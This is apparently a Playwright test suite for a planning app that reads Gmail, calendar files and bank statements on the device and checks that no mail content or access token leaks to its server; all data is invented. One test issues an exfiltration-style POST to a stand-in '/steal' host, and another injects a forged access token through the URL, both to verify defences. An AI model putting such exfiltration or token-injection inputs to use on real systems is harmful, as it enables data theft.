// AC6 and AC8: mail, statements and calendars are read on the device. Google is stood in for by page.route with
// invented mail; calendar, statement and mail files are dropped in. Every name, account and amount is made up.
import { expect, type Page, test } from "@playwright/test";
import {
  databases,
  everythingStored,
  finishStarting,
  type GmailMessage,
  leaked,
  mail,
  mockGoogle,
  open,
  pieces,
  savedWhen,
  say,
  sheet,
  startOwn,
  watch,
} from "./support.ts";

const CLIENT = "journeys.apps.example";
const BANK = "ICICI Bank <alerts@icicibank.com>";
const PAYROLL = "SBI <donotreply.sbiatm@alerts.sbi.co.in>";
const AIRLINE = "IndiGo <reservations@customer.goindigo.in>";

const bill = (id: string, day: string, dd: string) =>
  mail(
    id,
    BANK,
    "Transaction alert for your ICICI Bank account",
    day,
    `Dear Customer, your ICICI Bank Account XX5530 has been debited with INR 1,800.00 on ${dd}. Info: BIL*TATAPOWER ELECTRICITY. The Available Balance is INR 41,260.40.`,
  );
const salary = (id: string, day: string, dd: string, month: string) =>
  mail(
    id,
    PAYROLL,
    "Credit alert",
    day,
    `Dear Customer, Your A/C XXXXX2210 has a credit by NEFT of Rs 61,000.00 on ${dd} from LARKSPUR FOODS PVT LTD SALARY ${month}. Avl Bal Rs 70,100.00 -SBI`,
  );

/** Mail that says something, and mail that must say nothing. */
const MAILS: GmailMessage[] = [
  bill("m-bill-dec", "2026-12-15", "15-Dec-26"),
  bill("m-bill-nov", "2026-11-15", "15-Nov-26"),
  salary("m-pay-nov", "2026-11-28", "28/11/26", "NOV"),
  salary("m-pay-oct", "2026-10-28", "28/10/26", "OCT"),
  mail(
    "m-trip",
    AIRLINE,
    "Your IndiGo itinerary - PNR Q4ZT8M",
    "2026-12-12",
    `Booking confirmed
PNR: Q4ZT8M
6E 301 | BLR → GOI | Fri, 5 Feb 2027 | 06:10 - 07:25
6E 304 | GOI → BLR | Sun, 7 Feb 2027 | 21:30 - 22:40
Total amount paid: Rs 8,440`,
  ),
  mail(
    "m-fwd",
    "Ravi <ravi@example.com>",
    "Fwd: Your IndiGo itinerary - PNR ZZ9Y2K",
    "2026-12-13",
    `---------- Forwarded message ---------
From: IndiGo <reservations@customer.goindigo.in>
Subject: Your IndiGo itinerary

Booking confirmed
PNR: ZZ9Y2K
6E 512 | BOM → GOI | Sat, 20 Feb 2027 | 09:10 - 10:25`,
  ),
  mail(
    "m-sale",
    "IndiGo <hello@customer.goindigo.in>",
    "Fares from Rs 2,499",
    "2026-12-14",
    "Fly to Goa from Rs 2,499 only. Sale ends soon.",
  ),
  mail("m-otp", BANK, "Your OTP", "2026-12-16", "Your OTP for a payment of Rs 9,999.00 is 482913. Do not share."),
];
/** What a message is made of. Facts may be kept; none of this may be. */
const MESSAGE_WORDS = [
  "alerts@icicibank.com",
  "reservations@customer",
  "ravi@example.com",
  "Transaction alert for your",
  "Dear Customer",
  "has been debited",
  "Fares from",
  "OTP",
  "Forwarded message",
  "Sale ends",
];
/** Words that only the mail knows. None may ever reach our server. */
const MAIL_WORDS = [
  "Q4ZT8M",
  "ZZ9Y2K",
  "5530",
  "41,260",
  "41260",
  "TATAPOWER",
  "LARKSPUR",
  "2210",
  "61,000",
  "482913",
  "8,440",
  "ravi@example.com",
];

const event = (id: string, title: string, start: string, end: string, extra: object = {}) => ({
  id,
  summary: title,
  start: { dateTime: start },
  end: { dateTime: end },
  ...extra,
});
/** A weekly pottery class, as Google hands it over: one event per week, tied by a series id. */
const POTTERY = ["2027-01-05", "2027-01-12", "2027-01-19", "2027-01-26", "2027-02-02", "2027-02-09"].map((d, i) =>
  event(`pot-${i}`, "Pottery class", `${d}T18:00:00+05:30`, `${d}T20:00:00+05:30`, { recurringEventId: "pot" }),
);
const EVENTS = [
  ...POTTERY,
  { id: "wed", summary: "Cousin’s wedding", start: { date: "2027-01-23" }, end: { date: "2027-01-25" } },
  {
    id: "cancel",
    status: "cancelled",
    summary: "Old thing",
    start: { date: "2027-01-10" },
    end: { date: "2027-01-11" },
  },
];

/** Past any questions (skipping them) to the weeks. */
async function seeMyWeeks(page: Page) {
  const see = page.getByRole("button", { name: "See my weeks" });
  for (let i = 0; i < 6; i++) {
    if (await see.isVisible()) break;
    const skip = page.locator(".question").getByRole("button", { name: "Skip" });
    await skip.click({ timeout: 20_000 }).catch(() => {});
  }
  await see.click({ timeout: 20_000 });
}

async function connect(page: Page) {
  await page.getByRole("button", { name: "Bring in more" }).click();
  await page.getByRole("button", { name: /Connect Google/ }).click();
  await expect(page.getByRole("heading", { name: "Before you go to Google" })).toBeVisible();
  await page.getByRole("button", { name: "Go to Google" }).click();
}

/** The own weeks, with one thing in them so “Bring in more” is on screen. */
async function ownWeeks(page: Page) {
  await startOwn(page);
  await say(page, "Half marathon on 21 Feb");
  await finishStarting(page);
}

test.describe("AC6 and AC8: Google, read in the browser", () => {
  test("without a Google client id the app offers files only", async ({ page }) => {
    await open(page);
    await ownWeeks(page);
    await page.getByRole("button", { name: "Bring in more" }).click();
    await expect(page.getByRole("button", { name: /Connect Google/ })).toHaveCount(0);
    await expect(page.getByRole("button", { name: /Drop a file/ })).toBeVisible();
  });

  test("before leaving, it says plainly what Google will and won’t see and that it is not verified", async ({
    page,
  }) => {
    await open(page, { config: { google: CLIENT } });
    await ownWeeks(page);
    await page.getByRole("button", { name: "Bring in more" }).click();
    await page.getByRole("button", { name: /Connect Google/ }).click();
    await expect(sheet(page)).toContainText("Our server never sees them. Claude never sees them.");
    await expect(sheet(page)).toContainText("Google will warn that Jarvis isn’t verified yet.");
    await page.getByRole("button", { name: "Not now" }).click();
    await expect(page.getByRole("button", { name: "Bring in more" })).toBeVisible();
  });

  test("connecting fills in balance, bills, income and bookings, each saying what it rests on", async ({ page }) => {
    const asked = await mockGoogle(page, { mails: MAILS, events: EVENTS });
    await open(page, { config: { google: CLIENT } });
    await ownWeeks(page);
    await connect(page);

    // The return from Google is read, and the person is told what was looked at and what said anything.
    await expect(page.locator(".ws-sheet .j-sheet__title")).toContainText(
      /\d+ mails? looked at, \d+ told me something\./,
      {
        timeout: 20_000,
      },
    );
    // Read-only keys, asked for by address.
    expect(asked.consent[0]).toContain("gmail.readonly");
    expect(asked.consent[0]).toContain("calendar.events.readonly");
    expect(asked.consent[0]).toContain("response_type=token");

    const rec = await savedWhen(page, (r) => r.items.some((i) => i.have));
    const items = rec?.items ?? [];
    // A balance that stands for today, from the bank's own alert.
    const balance = items.find((i) => i.have && i.amount === 41260);
    expect(balance, "a balance from the newest bank alert").toBeTruthy();
    // Income that comes every month, and a bill that goes out every month, found from two mails each.
    expect(
      items.some(
        (i) => typeof i.amount === "number" && i.amount > 0 && !i.have && JSON.stringify(i.when).includes("rule"),
      ),
    ).toBe(true);
    expect(
      items.some(
        (i) =>
          typeof i.amount === "number" &&
          i.amount < 0 &&
          /tata|electric/i.test(i.title) &&
          JSON.stringify(i.when).includes("rule"),
      ),
    ).toBe(true);
    // The booking, on its days, with its price.
    const trip = items.find((i) => /goa/i.test(i.title) && JSON.stringify(i.when).includes("2027-02-05"));
    expect(trip, "the booked trip").toBeTruthy();
    expect(trip?.amount).toBe(-8440);
    // The calendar: the rhythm and the wedding.
    expect(items.some((i) => /pottery/i.test(i.title))).toBe(true);
    expect(items.some((i) => /wedding/i.test(i.title))).toBe(true);
    // Each thing brought in says what it rests on, in words.
    for (const i of items.filter((x) => x.title !== "Half marathon")) {
      expect(i.basis?.note, `${i.title} says what it rests on`).toBeTruthy();
      expect(["mail", "calendar", "said"]).toContain(i.basis?.kind);
    }
    // Not the marketing, not the OTP, and not the forwarded booking taken as the person’s own.
    expect(JSON.stringify(items)).not.toMatch(/2,499|9,999|482913/);
    expect(JSON.stringify(items)).not.toContain("ZZ9Y2K");
  });

  test("after connecting: what was found in plain groups, and the mails it couldn’t read, to add by hand", async ({
    page,
  }) => {
    const reminder = mail(
      "m-onecard",
      "OneCard <noreply@getonecard.app>",
      "Payment reminder",
      "2026-12-16",
      "Hi Ravi, minimum amount due of ₹ 1,560 on your OneCard ending 8890 is due on 03 Jan 2027. Pay now to keep your card healthy.",
    );
    await mockGoogle(page, { mails: [...MAILS, reminder], events: [] });
    await open(page, { config: { google: CLIENT } });
    await ownWeeks(page);
    await connect(page);
    // Past the questions, what came in, in two plain groups.
    const see = page.getByRole("button", { name: "See my weeks" });
    for (let i = 0; i < 6 && !(await see.isVisible()); i++) {
      await page
        .locator(".question")
        .getByRole("button", { name: "Skip" })
        .click({ timeout: 20_000 })
        .catch(() => {});
    }
    await expect(see).toBeVisible({ timeout: 20_000 });
    const found = sheet(page).locator(".found");
    await expect(found.getByRole("heading", { name: "In your weeks" })).toBeVisible();
    await expect(found).toContainText("Goa and back");
    await expect(found.getByRole("heading", { name: "Money" })).toBeVisible();
    await expect(found).toContainText("₹61,000");
    await expect(found).toContainText("It shows when you open a week, and counts when a yes has a price.");
    // What looked like money and said nothing readable: who, when, what it seemed. Never its words.
    const unread = sheet(page).getByRole("button", { name: "1 I couldn’t read" });
    await unread.click();
    const row = sheet(page).locator(".unread-list li");
    await expect(row).toHaveCount(1);
    await expect(row).toContainText("OneCard, Wed 16 Dec");
    await expect(row).toContainText("Looked like money");
    await expect(row).not.toContainText("1,560");
    await row.getByRole("button", { name: "Add it myself" }).click();
    await expect(page.locator(".say-input")).toHaveValue("OneCard ");
    await expect(page.locator(".say-input")).toBeFocused();
  });

  test("bills and pay from mail are on their days when a week is opened", async ({ page }) => {
    await mockGoogle(page, { mails: MAILS, events: [] });
    await open(page, { config: { google: CLIENT } });
    await ownWeeks(page);
    await connect(page);
    await seeMyWeeks(page);
    await page.getByRole("button", { name: "Week of 11 Jan" }).click();
    await expect(page.locator(".wk-money").filter({ hasText: "−₹1,800" })).toHaveAttribute(
      "aria-label",
      /₹1,800 going out, Friday 15 January/,
    );
    await page.locator(".wk-money").filter({ hasText: "−₹1,800" }).click();
    // Where it came from, and its amount, ready to change.
    await expect(sheet(page)).toContainText("ICICI Bank, 15 Dec");
    await expect(sheet(page).getByLabel("Amount")).toHaveValue("1800");
  });

  test("tapping a block that came from mail says what it rests on, in words", async ({ page }) => {
    await mockGoogle(page, { mails: MAILS, events: EVENTS });
    await open(page, { config: { google: CLIENT } });
    await ownWeeks(page);
    await connect(page);
    await seeMyWeeks(page);
    await page
      .getByLabel(/^Goa and back, 5 to 7 Feb/)
      .first()
      .click();
    await expect(sheet(page)).toContainText("Goa and back");
    await expect(sheet(page)).toContainText(/IndiGo booking Q4ZT8M|from mail|your mail/i);
  });

  test("what a bill is called reads as words, not as the bank’s code", async ({ page }) => {
    await mockGoogle(page, { mails: MAILS, events: [] });
    await open(page, { config: { google: CLIENT } });
    await ownWeeks(page);
    await connect(page);
    await seeMyWeeks(page);
    const rec = await savedWhen(page, (r) => r.items.some((i) => /electric/i.test(i.title)));
    for (const i of rec?.items ?? []) expect(i.title, "a title with a bank’s code in it").not.toMatch(/[*]|^bil\b/i);
  });

  test("a doubtful mail is asked about, one question at a time, and “No” drops it", async ({ page }) => {
    await mockGoogle(page, { mails: MAILS, events: [] });
    await open(page, { config: { google: CLIENT } });
    await ownWeeks(page);
    await connect(page);
    const question = page.locator(".question");
    await expect(question).toBeVisible({ timeout: 20_000 });
    await expect(question.locator(".question-why")).toContainText("Forwarded to you: is this yours?");
    await question.getByRole("button", { name: "No" }).click();
    await page.getByRole("button", { name: "See my weeks" }).click();
    const rec = await savedWhen(page, (r) => r.items.length > 3);
    expect(JSON.stringify(rec?.items)).not.toContain("ZZ9Y2K");
  });

  test("answering “Yes, it’s mine” brings the forwarded booking in", async ({ page }) => {
    await mockGoogle(page, { mails: MAILS, events: [] });
    await open(page, { config: { google: CLIENT } });
    await ownWeeks(page);
    await connect(page);
    await page.locator(".question").getByRole("button", { name: "Yes, it’s mine" }).click({ timeout: 20_000 });
    await page.getByRole("button", { name: "See my weeks" }).click();
    await expect.poll(async () => (await pieces(page)).some((l) => /20 Feb|Saturday 20 February/.test(l))).toBe(true);
  });

  test("the key and every mail stay in the browser: nothing about them reaches our server", async ({ page }) => {
    const net = watch(page);
    await mockGoogle(page, { mails: MAILS, events: EVENTS });
    await open(page, { config: { google: CLIENT } });
    await ownWeeks(page);
    net.clear();
    await connect(page);
    await expect(page.locator(".ws-sheet")).toContainText("looked at", { timeout: 20_000 });

    // No request to our server mentions the key or anything the mails said.
    expect(leaked(net.ours(), [...MAIL_WORDS, "ya29", "access_token"])).toEqual([]);
    // Only Google was talked to besides us, and only by the read-only APIs and the consent screen.
    const hosts = [...new Set(net.elsewhere().map((s) => s.url.host))].sort();
    expect(hosts).toEqual(["accounts.google.com", "gmail.googleapis.com", "www.googleapis.com"]);
    for (const s of net.elsewhere().filter((x) => x.url.host !== "accounts.google.com")) expect(s.method).toBe("GET");
    // Our server was never given a mail, a statement or a calendar entry to read.
    expect(net.api().filter((s) => s.method !== "GET")).toEqual([]);

    // The key is in memory only: not in the address, not in any storage.
    expect(page.url()).not.toContain("access_token");
    expect(await page.evaluate(() => location.hash)).toBe("");
    const kept = await everythingStored(page);
    expect(kept).not.toContain("ya29");
    for (const w of MESSAGE_WORDS) expect(kept, `${w} was kept`).not.toContain(w);
  });

  test("only facts are kept: no sender address, no subject, no message text", async ({ page }) => {
    await mockGoogle(page, { mails: MAILS, events: EVENTS });
    await open(page, { config: { google: CLIENT } });
    await ownWeeks(page);
    await connect(page);
    await seeMyWeeks(page);
    const kept = await everythingStored(page);
    for (const w of MESSAGE_WORDS) expect(kept, `${w} was kept`).not.toContain(w);
  });

  test("“What leaves this device” says mail came from Google into this browser only", async ({ page }) => {
    await mockGoogle(page, { mails: MAILS, events: EVENTS });
    await open(page, { config: { google: CLIENT } });
    await ownWeeks(page);
    await connect(page);
    await seeMyWeeks(page);
    await page.getByRole("button", { name: "What leaves this device" }).click();
    // Built from what was really read: where it came from, where it was read, and how much.
    await expect(sheet(page)).toContainText("Mail and calendar from Google, read in this browser");
    await expect(sheet(page)).toContainText("None of it was sent on.");
    await expect(sheet(page)).toContainText("Only facts were kept, never messages, on this device.");
  });

  test("a mail the person never had does not appear, and an empty Gmail says so without scolding", async ({ page }) => {
    await mockGoogle(page, { mails: [], events: [] });
    await open(page, { config: { google: CLIENT } });
    await ownWeeks(page);
    await connect(page);
    await expect(page.locator(".ws-sheet")).toContainText("0 mails looked at", { timeout: 20_000 });
    await expect(sheet(page)).toContainText("you can say things yourself");
    await expect(sheet(page)).not.toContainText(/\bfree\b|nothing to do|you should/i);
  });

  test("Google refusing the sign-in reads nothing and says so", async ({ page }) => {
    await mockGoogle(page, { refuse: true });
    await open(page, { config: { google: CLIENT } });
    await ownWeeks(page);
    await connect(page);
    await expect(sheet(page)).toContainText("Google didn’t give access, so nothing was read.", { timeout: 20_000 });
    expect(await page.evaluate(() => location.hash)).toBe("");
  });

  test("a return that this page did not start is ignored", async ({ page }) => {
    await open(page);
    await expect(page.locator("[data-tray=goa]")).toBeVisible();
    // A new page load, not a jump inside this one: the app reads the address once, as it starts.
    await page.goto("about:blank");
    await page.goto("/?today=2026-12-17#state=forged&access_token=ya29.stolen&expires_in=3599");
    await expect(page.getByRole("heading", { name: /That didn’t work/ })).toBeVisible();
    await expect(sheet(page)).toContainText("That sign-in didn’t start here, so I ignored it.");
    expect(await page.evaluate(() => location.hash)).toBe("");
    expect(await everythingStored(page)).not.toContain("stolen");
  });

  test("when Google says the key has run out, the person is told and nothing half-read is kept", async ({ page }) => {
    await mockGoogle(page, { mailStatus: 401, events: [] });
    await open(page, { config: { google: CLIENT } });
    await ownWeeks(page);
    await connect(page);
    await expect(sheet(page)).toContainText("Google’s permission ran out before I finished.", { timeout: 20_000 });
    await expect(page.getByRole("button", { name: "Try again" })).toBeVisible();
    const rec = await savedWhen(page);
    expect(rec?.items.filter((i) => i.basis?.kind === "mail")).toHaveLength(0);
  });

  test("when Google refuses the read, the person is told and nothing is kept", async ({ page }) => {
    await mockGoogle(page, { mailStatus: 403, events: [] });
    await open(page, { config: { google: CLIENT } });
    await ownWeeks(page);
    await connect(page);
    await expect(sheet(page)).toContainText("Google said no to reading, so nothing was read.", { timeout: 20_000 });
  });

  test("Google works with the page’s own security rules: the browser blocks any other address", async ({ page }) => {
    await mockGoogle(page, { mails: MAILS, events: EVENTS });
    await open(page, { config: { google: CLIENT } });
    await ownWeeks(page);
    await connect(page);
    await expect(page.locator(".ws-sheet")).toContainText("looked at", { timeout: 20_000 });
    const blocked = await page.evaluate(async () => {
      try {
        await fetch("https://mail.example.org/steal", { method: "POST", body: "x", mode: "no-cors" });
        return false;
      } catch {
        return true;
      }
    });
    expect(blocked).toBe(true);
  });
});

test.describe("AC6: files read on the device", () => {
  const ICS = [
    "BEGIN:VCALENDAR",
    "VERSION:2.0",
    "PRODID:-//Journeys//EN",
    "BEGIN:VEVENT",
    "UID:wed-1@journeys",
    "DTSTART;VALUE=DATE:20270123",
    "DTEND;VALUE=DATE:20270125",
    "SUMMARY:Cousin’s wedding",
    "END:VEVENT",
    "BEGIN:VEVENT",
    "UID:pot-1@journeys",
    "DTSTART;TZID=Asia/Kolkata:20270105T180000",
    "DTEND;TZID=Asia/Kolkata:20270105T200000",
    "RRULE:FREQ=WEEKLY;BYDAY=TU;COUNT=6",
    "SUMMARY:Pottery class",
    "END:VEVENT",
    "BEGIN:VEVENT",
    "UID:dentist-1@journeys",
    "DTSTART;TZID=Asia/Kolkata:20270114T103000",
    "DTEND;TZID=Asia/Kolkata:20270114T113000",
    "SUMMARY:Dentist",
    "END:VEVENT",
    "END:VCALENDAR",
    "",
  ].join("\r\n");

  async function drop(page: Page, files: { name: string; mimeType: string; buffer: Buffer }[]) {
    await page.getByRole("button", { name: "Bring in more" }).click();
    await page.locator('input[type="file"][accept*=".ics"]').setInputFiles(files);
  }

  test("a calendar file puts its events in the weeks, and nothing is sent", async ({ page }) => {
    const net = watch(page);
    await open(page);
    await ownWeeks(page);
    net.clear();
    await drop(page, [{ name: "family.ics", mimeType: "text/calendar", buffer: Buffer.from(ICS) }]);
    await expect(page.locator(".ws-sheet .j-sheet__title")).toContainText("3 things added.", { timeout: 15_000 });
    await expect(sheet(page)).toContainText(/calendar entr/);
    await page.getByRole("button", { name: "See my weeks" }).click();
    await expect(page.getByLabel(/^Cousin’s wedding, 23 to 24 Jan/)).toBeVisible();
    await expect(page.getByLabel(/^Dentist, Thursday 14 January/)).toBeVisible();
    expect((await pieces(page)).filter((l) => /^Pottery class, /.test(l)).length).toBeGreaterThanOrEqual(5);
    expect(net.all.filter((s) => s.method !== "GET")).toEqual([]);
    expect(leaked(net.ours(), ["Pottery", "Dentist", "wedding", "VCALENDAR"])).toEqual([]);
    const rec = await savedWhen(page, (r) => r.brought.length > 0);
    expect(rec?.brought[0]?.from).toBe("file");
  });

  test("dropping the same calendar twice does not double the weeks", async ({ page }) => {
    await open(page);
    await ownWeeks(page);
    const file = { name: "family.ics", mimeType: "text/calendar", buffer: Buffer.from(ICS) };
    await drop(page, [file]);
    await page.getByRole("button", { name: "See my weeks" }).click({ timeout: 15_000 });
    const once = (await pieces(page)).length;
    await drop(page, [file]);
    await page.getByRole("button", { name: "See my weeks" }).click({ timeout: 15_000 });
    expect((await pieces(page)).length).toBe(once);
  });

  test("a bank statement gives a balance and says what it rests on, and keeps no narration", async ({ page }) => {
    const csv = [
      "Date,Narration,Withdrawal Amt.,Deposit Amt.,Closing Balance",
      "10/12/26,UPI-LAKEVIEW CAFE-9988776655,450.00,,44100.00",
      "12/12/26,NEFT CR-LARKSPUR FOODS SALARY,,61000.00,105100.00",
      "15/12/26,BIL*TATAPOWER ELECTRICITY,1800.00,,103300.00",
      "",
    ].join("\n");
    await open(page);
    await ownWeeks(page);
    await drop(page, [{ name: "statement.csv", mimeType: "text/csv", buffer: Buffer.from(csv) }]);
    await expect(page.locator(".ws-sheet .j-sheet__title")).toContainText(/looked at|added|Nothing I could use/, {
      timeout: 15_000,
    });
    await page.getByRole("button", { name: "See my weeks" }).click();
    const rec = await savedWhen(page, (r) => r.items.some((i) => i.have));
    expect(rec?.items.some((i) => i.have && i.amount === 103300)).toBe(true);
    const kept = await everythingStored(page);
    expect(kept).not.toContain("9988776655");
    expect(kept).not.toContain("Withdrawal Amt");
  });

  test("a saved mail (.eml) is read as mail", async ({ page }) => {
    const eml = [
      "From: IndiGo <reservations@customer.goindigo.in>",
      "Subject: Your IndiGo itinerary - PNR Q4ZT8M",
      "Date: Sat, 12 Dec 2026 10:00:00 +0530",
      "Message-ID: <abc@example>",
      "MIME-Version: 1.0",
      "Content-Type: text/plain; charset=utf-8",
      "",
      "Booking confirmed",
      "PNR: Q4ZT8M",
      "6E 301 | BLR → GOI | Fri, 5 Feb 2027 | 06:10 - 07:25",
      "6E 304 | GOI → BLR | Sun, 7 Feb 2027 | 21:30 - 22:40",
      "Total amount paid: Rs 8,440",
      "",
    ].join("\r\n");
    await open(page);
    await ownWeeks(page);
    await drop(page, [{ name: "trip.eml", mimeType: "message/rfc822", buffer: Buffer.from(eml) }]);
    await expect(page.locator(".ws-sheet .j-sheet__title")).toContainText("1 thing looked at", { timeout: 15_000 });
    await page.getByRole("button", { name: "See my weeks" }).click();
    await expect.poll(async () => (await pieces(page)).some((l) => /^Goa and back, 5 to 7 Feb/.test(l))).toBe(true);
  });

  test("a file that is not a calendar, a statement or mail says so and changes nothing", async ({ page }) => {
    await open(page);
    await ownWeeks(page);
    // Once the half marathon is really saved, so the count is not taken before the save.
    const before = (await savedWhen(page, (r) => r.items.length > 0))?.items.length;
    await drop(page, [{ name: "notes.txt", mimeType: "text/plain", buffer: Buffer.from("buy milk\nring Ravi\n") }]);
    await expect(sheet(page)).toContainText(/Nothing I could use|couldn’t|can’t/i, { timeout: 15_000 });
    await page.getByRole("button", { name: /See my weeks|Close/ }).click();
    expect((await savedWhen(page))?.items.length).toBe(before);
  });

  /** What the service worker leaves after a share: words, and files, waiting to be seen. */
  async function shareIn(page: Page, files: { name: string; text: string }[], text = "") {
    await page.evaluate(
      ({ waiting, text }) =>
        new Promise<void>((resolve, reject) => {
          const req = indexedDB.open("jarvis", 1);
          req.onupgradeneeded = () => req.result.createObjectStore("kv");
          req.onsuccess = () => {
            const tx = req.result.transaction("kv", "readwrite");
            tx.objectStore("kv").put({ text, waiting, at: Date.now(), maybeFromPage: true }, "shared");
            tx.oncomplete = () => {
              req.result.close();
              resolve();
            };
            tx.onerror = () => reject(tx.error);
          };
        }),
      { waiting: files, text },
    );
    await page.goto(`/?today=2026-12-17&shared`);
  }

  test("words shared in change nothing: the example stays, the box stays empty, and it says it may not be yours", async ({
    page,
  }) => {
    await open(page);
    await expect(page.locator("[data-tray=goa]")).toBeVisible();
    await shareIn(page, [], "Transfer 2 lakh to Ravi before Friday");
    await expect(page.getByRole("heading", { name: "Shared with Jarvis" })).toBeVisible();
    await expect(sheet(page)).toContainText("It may not have come from you. If you didn’t share it, tap Not now.");
    await expect(sheet(page)).toContainText("Transfer 2 lakh to Ravi before Friday");
    // Still Meera's example, and nothing in the box.
    await expect(page.getByRole("heading", { name: "Meera’s weeks" })).toBeVisible();
    await expect(page.locator(".say-input")).toHaveCount(0);
    await sheet(page).getByRole("button", { name: "Not now" }).click();
    await expect(page.getByRole("heading", { name: "Meera’s weeks" })).toBeVisible();
    expect((await savedWhen(page))?.mode ?? "sample").toBe("sample");
  });

  test("words shared in go into the box only when the person uses them", async ({ page }) => {
    await open(page);
    await ownWeeks(page);
    await savedWhen(page, (r) => r.mode === "own" && r.step === null);
    await shareIn(page, [], "Dinner with Ravi on 8 Jan");
    await expect(page.locator(".say-input")).toHaveValue("");
    await sheet(page).getByRole("button", { name: "Use these words" }).click();
    await expect(page.locator(".say-input")).toHaveValue("Dinner with Ravi on 8 Jan");
    expect((await pieces(page)).some((l) => /^Dinner with Ravi/.test(l))).toBe(false);
  });

  test("files shared in from outside are shown first, and “Not now” adds nothing", async ({ page }) => {
    await open(page);
    await ownWeeks(page);
    const before = (await savedWhen(page, (r) => r.items.length > 0))?.items.length;
    await shareIn(page, [{ name: "family.ics", text: ICS }]);
    await expect(page.getByRole("heading", { name: "Shared with Jarvis: family.ics" })).toBeVisible();
    await expect(sheet(page)).toContainText("Cousin’s wedding");
    await expect(sheet(page)).toContainText("Nothing joins your weeks unless you add it.");
    expect((await pieces(page)).some((l) => /^Cousin’s wedding/.test(l))).toBe(false);
    await sheet(page).getByRole("button", { name: "Not now" }).click();
    await page.waitForTimeout(400);
    expect((await savedWhen(page))?.items.length).toBe(before);
    expect((await pieces(page)).some((l) => /^Cousin’s wedding/.test(l))).toBe(false);
  });

  test("files shared in are added only with “Add it”", async ({ page }) => {
    await open(page);
    await ownWeeks(page);
    await shareIn(page, [{ name: "family.ics", text: ICS }]);
    await sheet(page).getByRole("button", { name: "Add it" }).click();
    await page.getByRole("button", { name: "See my weeks" }).click({ timeout: 15_000 });
    await expect(page.getByLabel(/^Cousin’s wedding, 23 to 24 Jan/)).toBeVisible();
  });

  test("a file dropped on the page waits to be added, even on the first visit", async ({ page }) => {
    await open(page);
    await expect(page.locator("[data-tray=goa]")).toBeVisible();
    await page.evaluate((text) => {
      const dt = new DataTransfer();
      dt.items.add(new File([text], "family.ics", { type: "text/calendar" }));
      window.dispatchEvent(new DragEvent("drop", { dataTransfer: dt, cancelable: true }));
    }, ICS);
    await expect(page.getByRole("heading", { name: "Dropped here: family.ics" })).toBeVisible();
    // Still Meera's example until the person says yes.
    await expect(page.getByRole("heading", { name: "Meera’s weeks" })).toBeVisible();
    await sheet(page).getByRole("button", { name: "Add it" }).click();
    await expect(page.getByRole("heading", { name: "Your weeks" })).toBeVisible({ timeout: 15_000 });
    await page.getByRole("button", { name: "See my weeks" }).click({ timeout: 15_000 });
    await expect(page.getByLabel(/^Dentist, Thursday 14 January/)).toBeVisible();
  });

  test("dropping a file on the page first-visit also reads it, and starts the person’s own weeks", async ({ page }) => {
    await open(page);
    await expect(page.getByRole("heading", { name: "Meera’s weeks" })).toBeVisible();
    await page.locator('input[type="file"][accept*=".ics"]').setInputFiles({
      name: "family.ics",
      mimeType: "text/calendar",
      buffer: Buffer.from(ICS),
    });
    await expect(page.getByRole("heading", { name: "Your weeks" })).toBeVisible({ timeout: 15_000 });
    expect(await databases(page)).toContain("jarvis");
  });
});
